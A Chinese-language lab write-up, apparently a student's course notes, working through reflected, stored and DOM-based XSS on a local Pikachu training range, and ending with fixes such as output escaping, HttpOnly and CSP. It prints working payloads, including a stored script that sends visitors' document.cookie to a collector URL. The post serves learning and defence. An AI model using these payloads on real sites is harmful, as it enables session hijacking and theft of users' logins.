---
title: "Pikachu 靶场 XSS 三关：从弹窗到把 cookie 偷走"
date: 2026-12-05 18:00:00
tags:
  - 网络安全
  - 渗透测试
  - XSS
  - Pikachu
categories:
  - 课程笔记
---

环境还是本地 phpstudy 搭的那套，入口 `http://127.0.0.1/pikachu`。SQL 注入那六关打完，接着往下走 XSS 模块。

这篇按我实际打的顺序写：反射型 get、反射型 post、存储型、DOM 型。中间 pkxss 后台坏了大半个小时，那个坑单独放在第五节，估计不少人会栽在同一个地方。

一开始我以为 XSS 就是让页面弹个框，打完才发现弹框只是"证明我进来了"，真正的后果在后面——一条留言能把每个访问者的登录凭据抄走。

---

## 一、反射型 XSS（get）：先搞清楚输入去了哪儿

这一关的页面很朴素，一个输入框加一个 submit：

> Which NBA player do you like?

我第一次没急着上 payload，先输了 `kobe`，点提交。

![](/img/pikachu-xss/refl-get-01.png)

页面回了一句话："愿你和kobe一样，永远年轻，永远热血沸腾！"，下面还配了张科比的照片。

这一步看起来像废话，其实是整关的重点：**它证明了我输进去的东西，会被原样塞进页面的 HTML 里**。既然我的字能进页面，那我要做的只是让这些字变成标签。

顺手按 F12 看了下源码：

![](/img/pikachu-xss/refl-get-02.png)

输出点在这儿：

```html
<p class='notice'>who is {$_GET['message']}, I don't care!</p>
```

输入框那行的属性是：

```html
<input class="xss_in" type="text" maxlength="100" name="message">
```

`maxlength="100"` 是前端加的长度限制。这个东西只管住"手打"这一条路，管不住改地址栏，也不用管，因为我们接下来要发的 payload 才 31 个字符。

把输入换成：

```html
<script>alert('xss')</script>
```

点 submit，弹窗出来了。

![](/img/pikachu-xss/refl-get-03.png)

地址栏也跟着变了：

```
http://127.0.0.1/pikachu/vul/xss/xss_reflected_get.php?message=<script>alert(%27xss%27)</script>&submit=submit
```

浏览器把单引号编码成了 `%27`，其他字符没动。这也说明它是 GET：**payload 全程躺在 URL 里，服务器收到、回显、再原样吐回来**。

服务器根本不知道自己在输出一段脚本。它以为自己只是在拼一句话。

---

## 二、反射型 XSS（post）：同一个洞，换个入口

第二关页面长得一模一样，但表单的 `method` 改成了 `post`。

![](/img/pikachu-xss/refl-post-01.png)

同样的 payload 填进去，点 submit，一样弹。

![](/img/pikachu-xss/refl-post-02.png)

唯一的区别在地址栏：**它一点变化都没有**。

因为 POST 的参数不放在 URL 里，而是塞在 HTTP 请求体里。你在地址栏看到的永远是 `xss_reflected_post.php`，payload 藏在你眼睛看不到的地方。

这一关单独列出来是有道理的。它说明两件事：

1. 漏洞和"参数是 GET 还是 POST"没关系，只要你的输入会被原样输出，两种都能打
2. "URL 看起来很干净"不等于安全，`F12 → Network` 里点开那个请求，`Form Data` 一行就是 payload

之前打 SQL 注入的时候也吃过类似的教训——数字型那关以为 GET 才有注入，其实 POST 一样，只是参数换了地方放。

---

## 三、把 `alert` 换成真东西

弹框只能说明"代码被执行了"，这句话对老师没法交代。真要说明问题，得让页面自己把登录凭据交出来。

我把 payload 换成：

```html
<script>alert(document.cookie)</script>
```

结果是这样：

![](/img/pikachu-xss/refl-get-04.png)

弹窗里十六个字符：

```
PHPSESSID=bao2hacukgmn08782dgqeqfm14
```

这串东西就是 cookie。它的作用是让服务器认识你。

HTTP 协议本身不记人。你发一个请求，服务器处理完就忘了，下一个请求它不知道是不是同一个人。所以第一次见面，服务器给你发一张写着编号的条子：

```
PHPSESSID = bao2hacukgmn08782dgqeqfm14
```

浏览器替你收着这张条子（存在 cookie 里），此后每次访问这个站，浏览器自动把条子递过去。服务器拿编号去自己的本子上查：`bao2hac... → 已登录用户`，然后放行。

**它只认条子上的编号，不认人。**

所以谁拿到这个编号，谁就能换成别人的身份，全程不需要知道密码。这就是 XSS 最经典的用法——会话劫持。

顺便说一句，`alert(document.cookie)` 这行我一开始是往输入框里敲的，输入框窄，敲到后面只能看见尾巴：

![](/img/pikachu-xss/refl-get-05.png)

看着像没输全，其实内容在。这种"看起来不对"的时候最容易被自己骗，白折腾半天。后来改成直接编辑地址栏参数，一眼就能看全。

---

## 四、存储型 XSS：一条留言，等着所有人

这一关是个留言板，一个 textarea 加 submit。跟反射型最大的不同是——**它会把你的留言存进数据库**。

先看页面长什么样：

![](/img/pikachu-xss/stored-01.png)

我填的不是弹框，而是偷 cookie 的脚本：

```html
<script>new Image().src='http://127.0.0.1/pikachu/pkxss/xcookie/cookie.php?cookie='+document.cookie</script>
```

拆开看就三块：

- `document.cookie` 把你浏览器里的 cookie 读出来
- 拼成一个网址，cookie 挂在 `?cookie=` 后面
- `new Image().src = ...` 让浏览器去加载这张"图片"

最后这一步是关键。浏览器对图片请求基本不管跨域，只要 `src` 写了地址就会去请求。所以数据能发出去，而且：

- 页面不会跳转，受害者毫无感觉
- 不写 `<script src=...>`，不用等外部脚本加载
- 收到响应当垃圾丢掉就行，反正也不需要读回来

为什么不用 `location.href`？那会让整个页面跳走，人一眼就发现。用 `new Image()` 悄悄发完，页面原样还在。

提交之后，留言列表变成这样：

![](/img/pikachu-xss/stored-02.png)

**多了两条。** 上面一条是我之前测试用的 `1`，下面一条只有"删除"两个字，正文是空的。

空不代表没存进去。存进去的是 `<script>...</script>`，浏览器渲染页面时把标签当代码执行了，不会把标签本身显示出来。所以"看不见内容"恰恰是它生效的样子。

然后去 pkxss 后台看有没有收到东西：

![](/img/pikachu-xss/stored-03.png)

收到了。`cookie` 那列就是我的 `PHPSESSID`，`referer` 显示是从 `xss_stored.php` 发出来的，`useragent` 是我的 Chrome。

这三个字段基本就是攻击者要的全部信息：偷到了什么、从哪儿偷的、受害者是谁。

更值得记一笔的是：**这条记录不是我重新提交出来的**。我后来什么也没做，只是又打开了一次留言板页面，后台就多了一条。因为 payload 躺在数据库里，页面每次渲染，浏览器就执行一次，就再发一次请求。

这就是存储型和反射型最本质的差别。反射型要骗人点链接，点完就没了；存储型提交一次，之后**每个访问这个页面的人都在替你重新发起一次攻击**，包括管理员。

---

## 五、中间坏掉的那个后台

这一段是纯踩坑，但挺值得写，因为我卡了很久。

按套路提交完留言，去 `pkxss/pkxss_login.php` 用 `admin / 123456` 登录，页面直接甩一句：

```
数据库连接失败，请检查config.inc.php配置文件
```

第一反应是去看配置。`pkxss/inc/config.inc.php` 里写的是 `localhost / root / root / pkxss`，跟靶场主配置 `inc/config.inc.php` 只差主机名（一个 `localhost`，一个 `127.0.0.1`），密码库名都对。

改了半天主机名，还是这条报错。

后来才想到一个更基础的可能：**这个库压根没被创建过**。用 mysql 客户端一查：

```sql
show databases;
```

结果只有 `pikachu`，没有 `pkxss`。

Pikachu 主程序装的时候会建 `pikachu` 库，但 `pkxss` 是独立的一套，得单独初始化。目录里那个 `pkxss_install.php` 就是干这个的，它建四张表：

| 表 | 用途 |
|---|---|
| `users` | 后台账号 |
| `cookies` | 偷到的 cookie |
| `fish` | 钓鱼页拿到的账号密码 |
| `keypress` | 键盘记录 |

访问 `http://127.0.0.1/pikachu/pkxss/pkxss_install.php`，点一下"安装/初始化"就建好了。我图省事直接手工建的，四张表的 SQL 都在那个文件里，照抄就行。

**这个坑还有一个连带后果：之前提交的那条 payload 白打了。** 因为 `cookie.php` 一开头就 `connect()`，连不上库直接 `exit`，请求到了也存不下来。所以后台修好之后，得回去把留言板页面刷新一次，让浏览器重新执行一遍脚本。

现在回头看，那句报错其实说得很清楚——"配置"两个字把我带偏了，我一直在检查用户名密码，没想过是库不存在。

---

## 六、DOM 型 XSS：服务器全程没看见

这一关页面最简单，一个输入框一个按钮，点下去下面出现一行字：

> what do you see?

先按前面的习惯，输 `abc`，点 "click me!"：

![](/img/pikachu-xss/dom-02.png)

冒出来一个蓝色链接。我手贱点了一下，跳到了 404：

![](/img/pikachu-xss/dom-01.png)

注意地址栏：`/pikachu/vul/xss/abc`。

这就是答案——我输入的 `abc` 被拼成了一个链接的地址。既然地址是我控制的，那就能闭合它。

源码只有几行：

```javascript
function domxss(){
    var str = document.getElementById("text").value;
    document.getElementById("dom").innerHTML = "<a href='"+str+"'>what do you see?</a>";
}
```

`str` 被塞进 `href='...'` 的单引号里。所以先要一个 `'` 把属性闭合，再用 `>` 把 `<a>` 标签闭合，然后随便写自己的标签：

```html
'><img src=x onerror=alert(1)>
```

点 "click me!"，立刻弹：

![](/img/pikachu-xss/dom-03.png)

这次不用点那个链接。`src=x` 是个不存在的图，加载失败自动触发 `onerror`，弹窗就出来了。

**然后看地址栏，它还是干净的 `xss_dom.php`。**

再开 F12 的 Network 面板刷新，也找不到任何带 payload 的请求。因为这段拼接完全发生在浏览器里：服务器发来的 HTML 中，输入框写的是 `value=""`，是页面自己的 JS 把框里的值读出来、拼成标签、写进 `innerHTML`。

服务器不知道我输入了什么，也不知道页面上多了一个 `<img>`。

这也是这一关和其他两关最根本的区别。反射型是服务器把我发的东西拼进响应，它全程知情，日志里有；存储型是服务器把东西存进库再吐出来，日志和数据库都有；DOM 型是服务器只送了个空壳，剩下的活它没参与，**WAF、访问日志、代码审计全查不到**。

对攻击者来说，这一点的价值比"能弹框"大得多：它是服务端防御体系的结构性盲区。现在前端框架满天飞，数据从接口拿回来往 `innerHTML` 或者 `v-html` 里一塞，就是这种洞。

顺带说一句，这一关的 payload 只能自己手打，没法做成链接发给别人，因为它从输入框取值。真实的 DOM 型大多是从 `location.hash` 取值，那时候就能发链接了——`#` 后面的内容浏览器不会发给服务器，所以照样没有痕迹。

---

## 七、三种放一起看

| | 反射型 | 存储型 | DOM 型 |
|---|---|---|---|
| payload 在哪儿 | URL 或请求体 | 数据库 | 浏览器内存 |
| HTML 谁拼的 | 服务器 PHP | 服务器 PHP | 浏览器 JS |
| 服务器见过 payload 吗 | 见过 | 见过，还存了 | 完全没见过 |
| 触发方式 | 骗人点链接 | 谁访问谁中招 | 骗人点链接 |
| 影响面 | 一人一次 | 所有访问者，持续 | 一人一次 |
| 日志/WAF 痕迹 | 有 | 有 | 无 |
| 修在哪儿 | 服务端输出点 | 服务端输出点 | 前端 JS |

三个关系记这三句就够了：

**反射和存储差的是"存不存"。** 病根一样，都是输入被原样输出到 HTML。存储型多做一件事：把输出结果存下来，让后来的人替你反复触发。所以存储型等于一次会自动重放的反射型。

**DOM 和前两个差的是"谁拼"。** 前两个的 HTML 是服务器拼好送来的，浏览器照着渲染；DOM 型是浏览器自己拼。所以服务端那套防御对它全无效。

**隐蔽性是递增的。** 反射型的 payload 明晃晃躺在 URL 里，存储型至少在数据库留了记录，DOM 型在服务器上什么都查不到。

再往上抽象一层，XSS 和 SQL 注入其实是同一个错误的两种表现：**数据和代码的边界没划清**。SQL 注入是被 MySQL 解析器把输入当成了语句，XSS 是被 HTML 解析器把输入当成了标签。所以防护思路也一样——让数据永远只是数据。

---

## 八、怎么修

反射型、存储型是同一个改法，在输出点转义：

```php
echo htmlspecialchars($message, ENT_QUOTES, 'UTF-8');
```

`<` 变 `&lt;`，`>` 变 `&gt;`，浏览器看到的就是一串普通文字，不会当标签解析。

注意是**输出时转义**，不是入库前过滤。入库前过滤的坏处是数据被永久改坏了，导出到别的地方（比如客户端、报表）就带着实体编码，而输出转义只在需要的地方生效。存储型也不例外，虽然它在库里躺了一段，但真正危险的是被 `echo` 出来的那一刻。

DOM 型，上面这行没有任何用。因为它要转义的字符串根本没经过服务器。

这一关只能改前端：

```javascript
function domxss(){
    var str = document.getElementById("text").value;
    if (!/^https?:\/\//i.test(str)) {   // 只放行 http/https
        return;
    }
    var a = document.createElement("a");
    a.href = str;              // 值只是属性，不是 HTML
    a.textContent = "what do you see?";
    var box = document.getElementById("dom");
    box.innerHTML = "";
    box.appendChild(a);
}
```

两道锁：`createElement` 加 `textContent` 保证内容不被当代码解析；正则保证 `href` 里不会出现 `javascript:` 这种伪协议——不用标签也能执行，`javascript:alert(1)` 一样弹。

还有两道纵深防御，单独提一下：

- **HttpOnly**：给 `PHPSESSID` 加上这个标记，`document.cookie` 直接返回空，cookie 偷不走。但注意它挡不住"以你的身份发请求"，因为浏览器发请求时照样自动带 cookie，只是 JS 读不到而已
- **CSP**：限制页面能加载哪些来源的脚本，能挡住外链脚本和一部分内联脚本。但它对 `innerHTML` 里的 `<img onerror>` 这类事件属性不一定管用，别以为配了 CSP 就安全了

---

## 九、我踩的坑

**存储型提交完看到"两条留言"，以为重复提交了。** 其实一条是测试用的 `1`，另一条是 payload 本身——`<script>` 不显示，所以正文是空的。空的那条才是要的。

**后台报"数据库连接失败"，我一直在检查账号密码。** 实际是 `pkxss` 库没建，配置一个字都没错。这个报错文案太容易把人带偏。

**修好库之后记录还是空的。** 因为之前那次请求在 `cookie.php` 里被 `exit` 掉了，得回留言板刷新一次重新触发。

**DOM 那关顺手点了链接。** 结果跳到 404，反而成了最好的解释——404 的地址栏就是"我的输入变成了 URL"的直接证据。

**`alert(document.cookie)` 在输入框里看着像没输全。** 框太窄，光标在末尾，只看得见尾巴。别以为是自己打错了。

---

## 收尾

Pikachu 不判定通关。我的判据还是那句：做出了本来不该发生的事——页面执行了我写的代码、后台收到了我的 cookie、地址栏里出现了我拼的路径。

三个弹窗（get、post、DOM）证明的是"能执行"；存储型那条记录证明的是"能拿走别人的身份"。后者才是这门课要考的点。

XSS 模块还剩一个盲打，场景是先留言、等管理员登录后台触发，需要在后台找自己的 payload。原理和存储型一样，只是触发点看不见、要等。等有整块时间再打。

十三张过程截图在 `images/` 目录，按模块命名（`refl-get-*`、`refl-post-*`、`stored-*`、`dom-*`）。
